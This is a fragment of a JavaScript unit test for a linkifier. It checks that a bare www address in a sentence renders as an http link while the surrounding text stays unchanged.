  it('keeps a bare www address in the sentence', () => {
    const host = render('Open www.catalog.update.microsoft.com and search.');
    expect(host.textContent?.trim()).toBe('Open www.catalog.update.microsoft.com and search.');
    expect(host.querySelector('a')?.getAttribute('href')).toBe('http://www.catalog.update.microsoft.com');
  });
});
